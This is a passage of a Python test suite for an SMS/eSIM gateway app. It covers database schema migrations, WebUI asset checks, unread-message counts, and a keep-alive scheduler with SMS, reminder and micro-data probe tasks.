                " VALUES ('in', 0, ?, ?, ?, ?, ?)",
                (f"+1555000{i:04d}", f"body {i}", 1_700_000_000_000 + i, i, 1_700_000_000_000 + i),
            )
        conn.commit()
        conn.close()

    def test_v1_database_is_migrated_without_data_loss(self, tmp_path):
        from app.db import SCHEMA_VERSION, Database

        path = tmp_path / "gw.db"
        self._v1_db(path)
        db = Database(path)
        db.connect()
        try:
            assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == str(SCHEMA_VERSION)
            assert SCHEMA_VERSION >= 2
            assert db.scalar("SELECT COUNT(*) FROM sms_messages") == 25
            ddl = db.query("SELECT sql FROM sqlite_master WHERE name='sms_messages'")[0]["sql"]
            assert "address, ts" in ddl
            names = {r["name"] for r in db.query("SELECT name FROM sqlite_master WHERE type='index'")}
            assert {"idx_sms_ts", "idx_sms_slot", "idx_sms_dir", "idx_sms_fp"} <= names
            assert db.scalar("PRAGMA integrity_check") == "ok"
            # the v3 keep-alive columns land even on a v1 install
            cols = {r["name"] for r in db.query("PRAGMA table_info(keepalive_tasks)")}
            assert {"task_type", "sim_label", "channel_ids"} <= cols
            # same sid from another sender (post factory reset) is now storable
            db.execute(
                "INSERT INTO sms_messages(direction, slot_index, address, body, ts, system_sms_id, created_at)"
                " VALUES ('in', 0, '+999', 'x', 1, 0, 1)"
            )
            assert db.scalar("SELECT COUNT(*) FROM sms_messages") == 26
        finally:
            db.close()
        # idempotent: a second open must not migrate again
        db2 = Database(path)
        db2.connect()
        assert db2.scalar("SELECT COUNT(*) FROM sms_messages") == 26
        db2.close()


class TestKeepaliveV3Migration:
    """v2 → v3: add task_type / sim_label / channel_ids without losing rows."""

    @staticmethod
    def _v2_db(path):
        """A faithful copy of the *shipped* v2 keepalive_tasks schema."""
        import sqlite3

        conn = sqlite3.connect(str(path))
        conn.executescript("""
            CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);
            CREATE TABLE keepalive_tasks (
                id                  INTEGER PRIMARY KEY AUTOINCREMENT,
                name                TEXT NOT NULL,
                enabled             INTEGER NOT NULL DEFAULT 1,
                interval_ms         INTEGER NOT NULL,
                slot_index          INTEGER NOT NULL DEFAULT 0,
                se_index            INTEGER,
                iccid               TEXT,
                keep_iccid          TEXT,
                to_address          TEXT NOT NULL,
                message             TEXT NOT NULL,
                restore_previous    INTEGER NOT NULL DEFAULT 1,
                last_run_at         INTEGER,
                last_status         TEXT,
                last_error          TEXT,
                next_run_at         INTEGER,
                run_count           INTEGER NOT NULL DEFAULT 0,
                created_at          INTEGER NOT NULL,
                updated_at          INTEGER NOT NULL
            );
            CREATE TABLE keepalive_runs (
                id INTEGER PRIMARY KEY AUTOINCREMENT, task_id INTEGER NOT NULL,
                started_at INTEGER NOT NULL, finished_at INTEGER, status TEXT NOT NULL,
                trigger TEXT NOT NULL DEFAULT 'manual', detail TEXT, error TEXT
            );
            CREATE TABLE notification_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, kind TEXT NOT NULL,
                config TEXT NOT NULL DEFAULT '{}', enabled INTEGER NOT NULL DEFAULT 1,
                last_status TEXT, last_error TEXT, last_sent_at INTEGER,
                created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL
            );
            INSERT INTO meta VALUES ('schema_version', '2');
        """)
        conn.execute(
            "INSERT INTO keepalive_tasks(name, enabled, interval_ms, slot_index, se_index, iccid,"
            " keep_iccid, to_address, message, restore_previous, last_run_at, last_status,"
            " next_run_at, run_count, created_at, updated_at)"
            " VALUES ('香港卡保号', 1, 604800000, 0, 1, '8901400000000000003', '8901400000000000003',"
            " '+85290000000', 'keepalive', 1, 1700000000000, 'ok', 1700604800000, 4, 1, 2)"
        )
        conn.execute(
            "INSERT INTO keepalive_tasks(name, enabled, interval_ms, slot_index, to_address, message,"
            " restore_previous, run_count, created_at, updated_at)"
            " VALUES ('停用的老任务', 0, 86400000, 1, '+8613800000000', 'old', 0, 0, 3, 4)"
        )
        conn.execute(
            "INSERT INTO keepalive_runs(task_id, started_at, finished_at, status, trigger)"
            " VALUES (1, 1700000000000, 1700000001000, 'ok', 'scheduled')"
        )
        conn.execute(
            "INSERT INTO notification_channels(name, kind, config, enabled, created_at, updated_at)"
            " VALUES ('TG', 'telegram', '{\"bot_token\":\"t\",\"chat_id\":\"1\"}', 1, 1, 1)"
        )
        conn.commit()
        conn.close()

    def test_v2_to_v3_adds_columns_and_preserves_data(self, tmp_path):
        import shutil

        from app.db import SCHEMA_VERSION, Database

        path = tmp_path / "gw.db"
        self._v2_db(path)
        # the migration must be safe on a *copy* too (that is how it ships)
        copy_path = tmp_path / "gw-copy.db"
        shutil.copyfile(path, copy_path)
        before = __import__("sqlite3").connect(str(path))
        before_rows = before.execute("SELECT * FROM keepalive_tasks ORDER BY id").fetchall()
        before.close()

        db = Database(path)
        db.connect()
        try:
            assert SCHEMA_VERSION == 7
            assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            cols = {r["name"]: r for r in db.query("PRAGMA table_info(keepalive_tasks)")}
            assert {"task_type", "sim_label", "channel_ids"} <= set(cols)
            assert cols["task_type"]["dflt_value"] == "'sms'"
            assert cols["slot_index"]["notnull"] == 0          # reminders are unbound
            assert cols["to_address"]["dflt_value"] == "''"    # no phone number needed
            rows = db.query("SELECT * FROM keepalive_tasks ORDER BY id")
            assert len(rows) == len(before_rows) == 2
            # every pre-existing value survives untouched
            assert rows[0]["name"] == "香港卡保号"
            assert rows[0]["to_address"] == "+85290000000"
            assert rows[0]["message"] == "keepalive"
            assert rows[0]["keep_iccid"] == "8901400000000000003"
            assert rows[0]["run_count"] == 4 and rows[0]["last_status"] == "ok"
            assert rows[1]["enabled"] == 0 and rows[1]["slot_index"] == 1
            # new columns default to "an sms task with no explicit channels"
            assert [r["task_type"] for r in rows] == ["sms", "sms"]
            assert all(r["sim_label"] is None and r["channel_ids"] is None for r in rows)
            assert db.scalar("SELECT COUNT(*) FROM keepalive_runs") == 1
            assert db.scalar("PRAGMA integrity_check") == "ok"
            assert db.migration_notes["previous_version"] == 2
            assert sorted(db.migration_notes["keepalive_v3_added"]) == ["channel_ids", "sim_label", "task_type"]
        finally:
            db.close()

        # reopening a v3 database is a no-op (no duplicate columns / rerun)
        db2 = Database(path)
        db2.connect()
        try:
            assert db2.migration_notes["keepalive_v3_added"] == []
            names = [r["name"] for r in db2.query("PRAGMA table_info(keepalive_tasks)")]
            assert names.count("task_type") == 1
            assert db2.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db2.close()

        # a copy migrates independently to the same place
        db3 = Database(copy_path)
        db3.connect()
        assert db3.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        db3.close()

    def test_partially_migrated_db_is_completed(self, tmp_path):
        """Half-applied migration (one column present) finishes cleanly."""
        import sqlite3

        from app.db import Database

        path = tmp_path / "half.db"
        self._v2_db(path)
        conn = sqlite3.connect(str(path))
        conn.execute("ALTER TABLE keepalive_tasks ADD COLUMN task_type TEXT NOT NULL DEFAULT 'sms'")
        conn.commit()
        conn.close()
        db = Database(path)
        db.connect()
        try:
            cols = {r["name"] for r in db.query("PRAGMA table_info(keepalive_tasks)")}
            assert {"task_type", "sim_label", "channel_ids"} <= cols
            assert sorted(db.migration_notes["keepalive_v3_added"]) == ["channel_ids", "sim_label"]
            assert db.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db.close()

    def test_fresh_database_has_v3_columns(self, client):
        db = client.app.state.db
        cols = {r["name"]: r for r in db.query("PRAGMA table_info(keepalive_tasks)")}
        assert {"task_type", "sim_label", "channel_ids"} <= set(cols)
        assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"

    def test_migrated_v2_task_still_runs_as_sms(self, tmp_path):
        """An old row picked up by the new engine behaves exactly as before."""
        from starlette.testclient import TestClient

        from app.main import create_app

        path = tmp_path / "legacy.db"
        self._v2_db(path)
        app = create_app(
            data_dir=str(tmp_path / "d"), db_path=str(path),
            admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=False, testing=True,
        )
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            tasks = c.get("/api/v1/keepalive").json()["tasks"]
            assert len(tasks) == 2
            t = tasks[0]
            assert t["task_type"] == "sms" and t["slot_index"] == 0
            assert t["to"] == "+85290000000" and t["channel_ids"] == []
            assert t["sim_label"] is None
            # editing it with the v3 API works on the migrated row
            upd = c.patch(f"/api/v1/keepalive/{t['id']}", json={"interval_hours": 5}).json()["task"]
            assert upd["interval_hours"] == 5 and upd["task_type"] == "sms"


class TestFrontendAssets:
    """Static checks for the WebUI (no browser in CI)."""

    @staticmethod
    def _css_balance(css: str) -> tuple[int, int]:
        depth, max_depth, opens = 0, 0, 0
        i = 0
        while i < len(css):
            ch = css[i]
            if ch == "/" and css[i:i + 2] == "/*":
                end = css.find("*/", i + 2)
                i = len(css) if end < 0 else end + 2
                continue
            if ch == "{":
                depth += 1
                opens += 1
                max_depth = max(max_depth, depth)
            elif ch == "}":
                depth -= 1
            i += 1
        return depth, opens

    def test_css_braces_balanced(self, client):
        css = client.get("/static/style.css").text
        depth, opens = self._css_balance(css)
        assert depth == 0 and opens > 100

    def test_login_input_has_class_and_autocomplete(self, client):
        html = client.get("/").text
        assert 'id="login-password" class="input"' in html
        assert 'autocomplete="username"' in html
        assert 'value="admin"' in html

    def test_theme_initialised_before_paint(self, client):
        html = client.get("/").text
        head = html.split("</head>")[0]
        assert "asgw-theme" in head and 'meta[name="theme-color"]' in head
        js = client.get("/static/app.js").text
        assert "THEME_COLORS" in js and 'meta[name="theme-color"]' in js

    def test_css_features(self, client):
        css = client.get("/static/style.css").text
        for needle in (
            ".badge-offline",
            ".badge-warn",
            "min-height: 100dvh",
            "max-height: 90dvh",
            "@media (max-width: 560px)",
            ".input, select.input, textarea.input, .btn { font-size: 16px; }",
            ".btn-primary { background: var(--accent);",
            ".tab-with-dot { padding-right: 18px; }",
        ):
            assert needle in css, needle
        # the plain fallback must precede the color-mix gradient
        assert css.index(".btn-primary { background: var(--accent);") < css.index("@supports (background: color-mix")

    def test_js_reliability_features(self, client):
        js = client.get("/static/app.js").text
        for needle in (
            "new AbortController()",
            "API_TIMEOUT_DOWNLOAD = 320000",
            "WS_PING_MS = 25000",
            "WS_SILENCE_MS = 60000",
            "setEsimBusy",
            "指令已下发",
            "esimBusy",
            "profileReqId",
            "未知卡槽",
            "ev.code === 4401",
            "showEsimAlert",
            "modalBusy",
        ):
            assert needle in js, needle
        # 4401 must trigger the login view, not a retry loop
        assert "if (ev.code === 4401) { showLogin(); return; }" in js

    def test_html_has_banners_unknown_slot_and_svg_logout(self, client):
        html = client.get("/").text
        assert 'id="esim-alert"' in html and 'id="esim-status"' in html
        assert '<option value="unknown">未知卡槽</option>' in html
        assert "⎋" not in html and "logout-btn" in html and "<svg" in html

    def test_keepalive_reminder_ui(self, client):
        js = client.get("/static/app.js").text
        css = client.get("/static/style.css").text
        # modal field types used by the reminder form
        assert 'f.type === "textarea"' in js and 'class="input textarea"' in js
        assert 'f.type === "multicheck"' in js and 'class="multicheck"' in js
        # type picker + dynamic fields
        assert "仅通知提醒（不绑定当前手机 eSIM，自定义操作指南）" in js
        assert "自动切卡发短信保号" in js
        assert "保号操作指南 / 提示内容" in js
        # card rendering
        assert 'class="chip vowifi">仅提醒' in js
        assert '>自动发短信<' in js
        assert "不绑定手机卡槽" in js and "全部保号渠道" in js
        assert "立即提醒" in js and "立即发送一次保号提醒通知？" in js
        assert "act-edit" in js and "编辑" in js
        assert "ka-guide-body" in js
        # styled, pre-wrapped guide block
        assert ".ka-guide-body" in css and "white-space: pre-wrap" in css
        # empty state mentions both modes
        assert "自动切卡发短信" in js and "仅通知提醒" in js


class TestUnreadAccounting:
    """The SMS dot must clear as soon as the unread count reaches zero."""

    def test_unread_count_drops_to_zero(self, auth, agent):
        agent.send_sms_received(system_sms_id=7001, address="+15550001", body="one")
        assert _wait(lambda: auth.get("/api/v1/status").json()["counts"]["sms_unread"] == 1)
        msg_id = auth.get("/api/v1/sms").json()["messages"][0]["id"]
        assert auth.post(f"/api/v1/sms/{msg_id}/read").status_code == 200
        assert auth.get("/api/v1/status").json()["counts"]["sms_unread"] == 0
        assert auth.get("/api/v1/sms?unread_only=true").json()["total"] == 0

    def test_slot_unknown_filter(self, auth, agent):
        agent.send("sms_received", {"sub_id": 4242, "address": "+1", "body": "no slot",
                                    "received_at": int(time.time() * 1000), "system_sms_id": 7002})
        agent.send_sms_received(system_sms_id=7003, address="+2", body="slot zero", slot_index=0)
        assert _wait(lambda: auth.get("/api/v1/sms").json()["total"] == 2)
        unknown = auth.get("/api/v1/sms?slot_unknown=true").json()
        assert unknown["total"] == 1 and unknown["messages"][0]["slot_index"] is None
        known = auth.get("/api/v1/sms?slot_index=0").json()
        assert known["total"] == 1 and known["messages"][0]["address"] == "+2"


# ===========================================================================
# Phase 2A — scheduler correctness (long intervals, retry, restart)
# ===========================================================================
DAY_MS = 86_400_000
HOUR_MS = 3_600_000
EIGHT_HUNDRED_DAYS = 800 * DAY_MS


class FakeClock:
    """A monotonic millisecond clock the test moves by hand."""

    def __init__(self, start: int = 1_800_000_000_000) -> None:
        self.now = int(start)

    def __call__(self) -> int:
        return self.now

    def advance(self, ms: int) -> int:
        self.now += int(ms)
        return self.now

    def set(self, ms: int) -> int:
        self.now = int(ms)
        return self.now


def _ka_counters(app) -> tuple[int, int]:
    """(run rows, audit rows written under the keepalive category)."""
    db = app.state.db
    return (
        int(db.scalar("SELECT COUNT(*) FROM keepalive_runs") or 0),
        int(db.scalar("SELECT COUNT(*) FROM audit_events WHERE category='keepalive'") or 0),
    )


class TestLongIntervalScheduler:
    """An 800-day keep-alive must survive a restart and fire *on day 800*."""

    def test_800_day_reminder_survives_restart_and_fires_on_day_800(self, tmp_path):
        clock = FakeClock()
        db_path = tmp_path / "data" / "gw.db"
        run_events: list[dict] = []

        # ---- first boot: create the task, then shut the server down ---------
        app1 = create_app(
            data_dir=str(tmp_path / "data"), db_path=str(db_path),
            admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=False, testing=True,
        )
        app1.state.keepalive.clock = clock

        async def fake_notify(category, title, body, channel_ids=None):
            run_events.append({"title": title, "body": body})
            return [{"ok": True, "channel_id": 1, "name": "test"}]

        app1.state.keepalive.notifier = type("N", (), {"notify_event": staticmethod(fake_notify)})()
        with TestClient(app1) as c1:
            c1.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            created = c1.post("/api/v1/keepalive", json={
                "task_type": "reminder", "name": "800 天保号提醒", "sim_label": "Giffgaff",
                "message": "记得充值", "interval_days": 800, "interval_hours": 0,
            })
            assert created.status_code == 200, created.text
            task = created.json()["task"]
            assert task["interval_ms"] == EIGHT_HUNDRED_DAYS
            assert task["next_run_at"] == clock.now + EIGHT_HUNDRED_DAYS
            task_id = task["id"]
            assert [t["id"] for t in app1.state.keepalive.due_tasks()] == []

        # ---- restart: a *new* Database on the same file, as the server does --
        app2 = create_app(
            data_dir=str(tmp_path / "data"), db_path=str(db_path),
            admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=False, testing=True,
        )
        k2 = app2.state.keepalive
        k2.clock = clock
        k2.notifier = type("N", (), {"notify_event": staticmethod(fake_notify)})()
        assert app2.state.db.path == db_path
        with TestClient(app2) as c2:
            c2.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            reopened = k2.get_row(task_id)
            assert reopened["next_run_at"] == clock.now + EIGHT_HUNDRED_DAYS
            assert k2.history(task_id) == []

            # day 799: still exactly one day early — nothing is due, nothing runs
            clock.advance(EIGHT_HUNDRED_DAYS - DAY_MS)
            assert k2.due_tasks() == []
            assert c2.portal.call(k2.tick) == []
            assert run_events == []
            assert int((k2.get_row(task_id))["run_count"]) == 0

            # day 800: the scheduler fires it automatically
            clock.advance(DAY_MS)
            results = c2.portal.call(k2.tick)
            assert [r["task_id"] for r in results] == [task_id]
            assert results[0]["status"] == "ok"
            assert len(run_events) == 1 and "800 天保号提醒" in run_events[0]["title"]

            row = k2.get_row(task_id)
            assert row["run_count"] == 1 and row["last_status"] == "ok"
            assert row["last_run_at"] == clock.now
            # …and the next occurrence is another 800 days out
            assert row["next_run_at"] == clock.now + EIGHT_HUNDRED_DAYS
            assert k2.due_tasks() == []
            # firing twice on the same day is impossible
            assert c2.portal.call(k2.tick) == []
            assert len(run_events) == 1

    def test_disabled_800_day_task_never_fires(self, tmp_path):
        clock = FakeClock()
        app = create_app(
            data_dir=str(tmp_path / "d2"), admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=False, testing=True,
        )
        app.state.keepalive.clock = clock
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            task = c.post("/api/v1/keepalive", json={
                "task_type": "reminder", "name": "停用", "message": "x",
                "interval_days": 800, "enabled": False,
            }).json()["task"]
            assert task["next_run_at"] is None
            clock.advance(EIGHT_HUNDRED_DAYS * 2)
            assert app.state.keepalive.due_tasks() == []


class TestScheduledFailureRetry:
    """A transient failure must retry in ≤1 hour, never after another interval."""

    def _channel(self, auth):
        return auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://h.example.com/retry"},
        }).json()["channel"]

    def _reminder(self, auth, **over):
        payload = {
            "task_type": "reminder", "name": "800 天提醒", "sim_label": "Giffgaff",
            "message": "记得充值", "interval_days": 800,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload).json()["task"]

    def _run_with_clock(self, auth, ka, task_id, *, trigger, clock):
        """Run on the app loop with ``clock`` already active for the whole run.

        Patching the clock from the test thread only takes effect once the
        coroutine starts, which would let ``_start_run`` and ``_record_run``
        read different times (and ``created_at`` look like it is in the future).
        """
        async def go():
            ka.clock = clock
            return await ka.execute(task_id, trigger=trigger)

        return auth.portal.call(go)

    def test_scheduled_failure_retries_in_one_hour_not_800_days(self, auth, monkeypatch):
        channel = self._channel(auth)
        task = self._reminder(auth, channel_ids=[channel["id"]])
        ka = auth.app.state.keepalive

        async def boom(row, title, body):
            raise RuntimeError("network down")

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", boom)
        start = int(time.time() * 1000) + DAY_MS
        clock = FakeClock(start)
        summary = self._run_with_clock(auth, ka, task["id"], trigger="scheduled", clock=clock)
        assert summary["status"] == "failed"
        # a crashed channel still surfaces an actionable error
        assert "未找到已启用的通知渠道" in summary["error"]

        row = ka.get_row(task["id"])
        assert row["last_run_at"] == start
        # the regression: this used to be 800 days (69 120 000 000 ms)
        assert row["next_run_at"] - row["last_run_at"] == HOUR_MS
        assert row["next_run_at"] == start + HOUR_MS
        # the user is told what happened, with the retry ETA
        assert any("定时任务失败，将在 60 分钟后自动重试" in line for line in summary["detail"])
        # the retry note is persisted in the run log, not only in the response
        runs = ka.history(task["id"])
        assert any("将在 60 分钟后自动重试" in line for line in json.loads(runs[0]["detail"]))
        # and the task really is due again an hour later (and not a second sooner)
        ka.clock = FakeClock(row["next_run_at"] - 1)
        assert ka.due_tasks() == []
        ka.clock = FakeClock(row["next_run_at"])
        assert [r["id"] for r in ka.due_tasks()] == [task["id"]]

    def test_scheduled_failure_waits_interval_when_shorter_than_an_hour(self, auth, monkeypatch):
        # a zero interval is still rejected outright
        assert auth.post("/api/v1/keepalive", json={
            "task_type": "reminder", "name": "每小时", "message": "x",
            "interval_days": 0, "interval_hours": 0,
        }).status_code == 422
        # a 1-hour task: retry_ms = min(interval, 1h) = interval
        task = auth.post("/api/v1/keepalive", json={
            "task_type": "reminder", "name": "每小时", "message": "x",
            "interval_days": 0, "interval_hours": 1,
        }).json()["task"]
        ka = auth.app.state.keepalive

        async def boom(category, title, body, channel_ids=None):
            return [{"ok": False, "channel_id": 1, "name": "x", "error": "boom"}]

        monkeypatch.setattr(auth.app.state.notifier, "notify_event", boom)
        summary = self._run_with_clock(
            auth, ka, task["id"], trigger="scheduled", clock=FakeClock()
        )
        assert summary["status"] == "failed"
        row = ka.get_row(task["id"])
        assert row["next_run_at"] - row["last_run_at"] == HOUR_MS

    def test_manual_failure_leaves_next_run_untouched(self, auth, monkeypatch):
        channel = self._channel(auth)
        task = self._reminder(auth, channel_ids=[channel["id"]])
        ka = auth.app.state.keepalive
        before = ka.get_row(task["id"])
        scheduled_for = before["next_run_at"]
        assert scheduled_for - before["created_at"] == EIGHT_HUNDRED_DAYS

        async def boom(row, title, body):
            raise RuntimeError("bad token")

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", boom)
        # well inside the schedule, so the result is unambiguous
        summary = self._run_with_clock(
            auth, ka, task["id"], trigger="manual",
            clock=FakeClock(before["created_at"] + DAY_MS),
        )
        assert summary["status"] == "failed"
        row = ka.get_row(task["id"])
        # a failed *test* must not wipe or push out the long-term schedule
        assert row["next_run_at"] == scheduled_for
        assert row["last_status"] == "failed"
        assert row["run_count"] == 1
        # (and it is not silently rescheduled to "now + 1 hour" either)
        assert row["next_run_at"] != row["last_run_at"] + HOUR_MS

    def test_manual_failure_of_never_run_task_still_schedules(self, auth, monkeypatch):
        """A brand-new task with next_run_at NULL gets *some* schedule back."""
        channel = self._channel(auth)
        task = self._reminder(auth, channel_ids=[channel["id"]])
        ka = auth.app.state.keepalive
        db = auth.app.state.db
        db.execute("UPDATE keepalive_tasks SET next_run_at = NULL WHERE id = ?", (task["id"],))

        async def boom(row, title, body):
            raise RuntimeError("nope")

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", boom)
        self._run_with_clock(auth, ka, task["id"], trigger="manual", clock=FakeClock())
        row = ka.get_row(task["id"])
        assert row["next_run_at"] == row["last_run_at"] + EIGHT_HUNDRED_DAYS

    def test_manual_success_advances_by_the_full_interval(self, auth, mock_http):
        self._channel(auth)
        task = self._reminder(auth)
        ka = auth.app.state.keepalive
        start = int(time.time() * 1000) + DAY_MS
        summary = self._run_with_clock(
            auth, ka, task["id"], trigger="manual", clock=FakeClock(start)
        )
        assert summary["status"] == "ok"
        row = ka.get_row(task["id"])
        assert row["next_run_at"] == row["last_run_at"] + EIGHT_HUNDRED_DAYS
        assert row["last_run_at"] == start

    def test_scheduled_success_advances_by_the_full_interval(self, auth, mock_http):
        self._channel(auth)
        task = self._reminder(auth)
        ka = auth.app.state.keepalive
        start = int(time.time() * 1000) + DAY_MS
        summary = self._run_with_clock(
            auth, ka, task["id"], trigger="scheduled", clock=FakeClock(start)
        )
        assert summary["status"] == "ok"
        row = ka.get_row(task["id"])
        assert row["next_run_at"] == row["last_run_at"] + EIGHT_HUNDRED_DAYS

    def test_sms_scheduled_failure_also_retries_in_an_hour(self, auth, agent):
        task = auth.post("/api/v1/keepalive", json={
            "name": "800 天短信", "interval_days": 800, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        agent.fail_next["send_sms"] = ("NO_SERVICE", "SMS_FAILED")
        ka = auth.app.state.keepalive
        summary = self._run_with_clock(
            auth, ka, task["id"], trigger="scheduled", clock=FakeClock()
        )
        assert summary["status"] == "failed"
        row = ka.get_row(task["id"])
        assert row["next_run_at"] - row["last_run_at"] == HOUR_MS
        assert any("将在 60 分钟后自动重试" in line for line in summary["detail"])

    def test_retry_after_scheduled_failure_reuses_the_wakeup(self, auth, monkeypatch):
        """After the 1-hour retry succeeds the task returns to its 800-day rhythm."""
        self._channel(auth)
        task = self._reminder(auth)
        ka = auth.app.state.keepalive
        failures = {"n": 1}

        async def flaky(row, title, body):
            if failures["n"]:
                failures["n"] -= 1
                return {"ok": False, "status_code": 500, "error": "HTTP 500: nope"}
            return {"ok": True, "status_code": 200}

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", flaky)
        clock = FakeClock(int(time.time() * 1000) + DAY_MS)
        first = self._run_with_clock(auth, ka, task["id"], trigger="scheduled", clock=clock)
        assert first["status"] == "failed"
        row = ka.get_row(task["id"])
        retry_at = row["next_run_at"]
        assert retry_at == clock.now + HOUR_MS

        clock.set(retry_at)
        results = auth.portal.call(lambda: ka.tick())
        assert [r["status"] for r in results] == ["ok"]
        row = ka.get_row(task["id"])
        assert row["next_run_at"] == clock.now + EIGHT_HUNDRED_DAYS
        assert row["run_count"] == 2


# ===========================================================================
# Phase 2A — keep-alive type 3: micro_data (蜂窝微流量) & type 4: call (短拨号)
# ===========================================================================
PING_URL = "https://connectivitycheck.gstatic.com/generate_204"
DIAL_TO = "+447700900123"


class TestKeepaliveMicroData:
    def _create(self, auth, **over):
        payload = {
            "task_type": "micro_data", "name": "英国卡微流量",
            "interval_days": 30, "slot_index": 0,
            "keep_iccid": "8901260000000000002",
            "restore_previous": True,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload)

    # ------------------------------------------------------------- creation
    def test_create_defaults(self, auth):
        res = self._create(auth)
        assert res.status_code == 200, res.text
        task = res.json()["task"]
        assert task["task_type"] == "micro_data"
        assert task["ping_url"] == PING_URL          # protocol default
        assert task["slot_index"] == 0               # defaults to 0
        assert task["to"] == "" and task["message"] == ""
        assert task["keep_iccid"] == "8901260000000000002"
        assert task["ring_secs"] is None             # call-only field
        assert task["next_run_at"] is not None and task["enabled"] is True

    def test_create_custom_ping_url(self, auth):
        task = self._create(auth, ping_url="http://cp.cloudflare.com/generate_204").json()["task"]
        assert task["ping_url"] == "http://cp.cloudflare.com/generate_204"

    def test_blank_ping_url_falls_back_to_default(self, auth):
        task = self._create(auth, ping_url="   ").json()["task"]
        assert task["ping_url"] == PING_URL

    def test_ping_url_validation(self, auth):
        for bad in ("ftp://example.com/x", "example.com/x", "https://", "https://a b.com/x"):
            assert self._create(auth, ping_url=bad).status_code == 422, bad
        assert self._create(auth, ping_url="https://" + "a" * 600).status_code == 422

    def test_micro_data_needs_no_recipient(self, auth):
        """Unlike sms/call, a probe has no phone number to send to."""
        for to in ("", "   "):
            res = self._create(auth, to=to)
            assert res.status_code == 200, (to, res.text)
            assert res.json()["task"]["to"] == ""
        # a number is *allowed*, just not required (and is kept verbatim)
        kept = self._create(auth, to="+85290000000")
        assert kept.status_code == 200
        assert kept.json()["task"]["to"] == "+85290000000"

    def test_unknown_type_rejected(self, auth):
        assert self._create(auth, task_type="carrier_pigeon").status_code == 422

    # ------------------------------------------------------------- execution
    def test_manual_run_switches_probes_and_restores(self, auth, agent):
        agent.clear_commands()
        task = self._create(auth).json()["task"]
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200, res.text
        run = res.json()["run"]
        assert run["status"] == "ok" and run["error"] is None
        types = [c["type"] for c in agent.commands]
        # list_profiles → enable keep → micro_data_ping → enable previous
        assert types == ["list_profiles", "enable_profile", "micro_data_ping", "enable_profile"], types
        enables = [c["payload"]["iccid"] for c in agent.commands_of("enable_profile")]
        assert enables == ["8901260000000000002", "8901260000000000001"]
        ping = agent.commands_of("micro_data_ping")[0]["payload"]
        assert ping["slot_index"] == 0
        assert ping["url"] == PING_URL
        assert 0 < ping["timeout_ms"] <= 120_000
        # the run log records the HTTP status + latency
        assert "微流量探测完成: HTTP 204 (420ms)" in run["detail"]
        # no SMS was sent or recorded
        assert auth.get("/api/v1/sms?direction=out").json()["total"] == 0
        # bookkeeping + audit
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["run_count"] == 1 and row["last_status"] == "ok"
        assert row["next_run_at"] > time.time() * 1000
        audit = auth.get("/api/v1/audit?category=keepalive").json()["events"]
        assert any(e["action"] == "run" and e["status"] == "ok" and "微流量探测已完成" in e["message"]
                   for e in audit)

    def test_manual_run_uses_custom_url_and_no_restore(self, auth, agent):
        agent.clear_commands()
        task = self._create(auth, ping_url="https://example.org/gen_204",
                            restore_previous=False).json()["task"]
        assert auth.post(f"/api/v1/keepalive/{task['id']}/run").status_code == 200
        assert agent.commands_of("micro_data_ping")[0]["payload"]["url"] == "https://example.org/gen_204"
        assert len(agent.commands_of("enable_profile")) == 1  # no restore

    def test_ping_failure_marks_run_failed(self, auth, agent):
        task = self._create(auth).json()["task"]
        agent.fail_next["micro_data_ping"] = ("no cellular data", "PING_FAILED")
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502, res.text
        body = res.json()
        # the agent's raw reason is kept, and the run log says where it failed
        assert body["error"] == "no cellular data"
        assert any("失败: no cellular data" in line for line in body["run"]["detail"])
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["last_status"] == "failed"

    def test_data_denied_is_translated(self, auth, agent):
        task = self._create(auth).json()["task"]
        agent.fail_next["micro_data_ping"] = ("data off", "DATA_DENIED")
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        # keep-alive runs report the agent's own wording (stable contract)
        assert "data off" in res.json()["error"]

    def test_agent_offline_fails_without_touching_phone(self, auth):
        task = self._create(auth).json()["task"]
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        assert "未连接" in res.json()["error"]

    def test_timeout_restores_previous_profile(self, auth, agent):
        task = self._create(auth).json()["task"]
        ka = auth.app.state.keepalive
        ka.switch_settle_secs = 5.0
        ka.run_timeout_secs = 1.0
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        assert "超时" in res.json()["error"]
        enables = [c["payload"]["iccid"] for c in agent.commands_of("enable_profile")]
        assert enables == ["8901260000000000002", "8901260000000000001"]
        assert agent.commands_of("micro_data_ping") == []

    def test_unbound_keep_card_uses_current_profile(self, auth, agent):
        """No keep_iccid → the card already enabled is the keep card: no switch."""
        agent.clear_commands()
